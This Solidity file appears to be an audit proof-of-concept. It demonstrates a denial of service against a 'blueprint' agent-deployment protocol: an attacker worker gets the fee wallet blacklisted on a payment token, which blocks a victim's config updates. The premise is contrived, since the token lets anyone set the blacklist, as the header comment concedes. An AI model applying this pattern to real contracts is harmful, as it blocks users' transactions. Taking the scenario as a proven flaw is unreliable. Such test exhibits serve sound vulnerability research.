// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

// Blacklistable payment token (USDT/USDC-style). Note: in the real protocol the
// update fee is paid to feeCollectionWalletAddress, not to the worker, so the
// closest realistic variant is the fee recipient being blacklisted on the token.
contract BlacklistToken_9120_L08_r2 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => bool) public blacklisted;
    uint256 public totalSupply;

    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a; return true;
    }
    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        require(!blacklisted[f], "sender blacklisted");
        require(!blacklisted[t], "recipient blacklisted");
        require(balanceOf[f] >= a, "balance");
        require(allowance[f][msg.sender] >= a, "allowance");
        balanceOf[f] -= a; balanceOf[t] += a; allowance[f][msg.sender] -= a; return true;
    }
    function setBlacklisted(address u, bool b) external { blacklisted[u] = b; }
}

contract Exploit_9120_L08_r2 is ExhibitHarness {
    BlacklistToken_9120_L08_r2 bToken;
    address victim = makeAddr("victim");
    address goodWorker = makeAddr("goodWorker");
    address attacker;
    address feeWallet;

    function _setup() internal {
        bToken = new BlacklistToken_9120_L08_r2();
        bToken.mint(victim, 10_000e18);
        blueprint.addPaymentAddress(address(bToken));
        blueprint.setCreateAgentTokenCost(address(bToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(bToken), 100e18);
        vm.prank(victim);
        bToken.approve(address(blueprint), type(uint256).max);
        feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        _measureToken(address(bToken));
        _impact("token_decimals", 18);
    }

    function _makeRequest(bytes32 pid) internal returns (bytes32 rid) {
        vm.prank(victim);
        rid = blueprint.createAgentWithToken(pid, "prop", dummyAddress, "https://app.crestal.network", address(bToken));
    }

    function _tryUpdate(bytes32 pid, bytes32 rid, string memory cfg) internal returns (bool ok) {
        vm.prank(victim);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pid, rid, cfg)
        );
    }

    function exploit() internal override {
        _setup();
        attacker = makeAddr("attackerWorker");
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pidA = keccak256("projA");
        bytes32 pidB = keccak256("projB");
        bytes32 ridA = _makeRequest(pidA);
        bytes32 ridB = _makeRequest(pidB);

        // before: normal worker picks request A, victim updates config fine
        vm.prank(goodWorker);
        blueprint.submitDeploymentRequest(pidA, ridA);
        vm.prank(victim);
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidA, ridA, "cfg1"
        ));
        bool okBefore = _tryUpdate(pidA, ridA, "cfg1");
        assertTrue(okBefore, "probe before failed");

        // attacker registers as unvetted worker and picks up the open request B
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("pk");
        blueprint.submitDeploymentRequest(pidB, ridB);
        vm.stopPrank();

        // attacker gets the fee payout recipient (fee collection wallet) blacklisted
        // on the blacklistable payment token; every ERC20 transfer to it now reverts
        vm.prank(attacker);
        bToken.setBlacklisted(feeWallet, true);

        // after: victim's fresh config update on request B is permanently blocked
        vm.prank(victim);
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidB, ridB, "cfg2"
        ));
        bool okAfter = _tryUpdate(pidB, ridB, "cfg2");
        assertFalse(okAfter, "update was NOT blocked - vulnerability not demonstrated");
    }
}
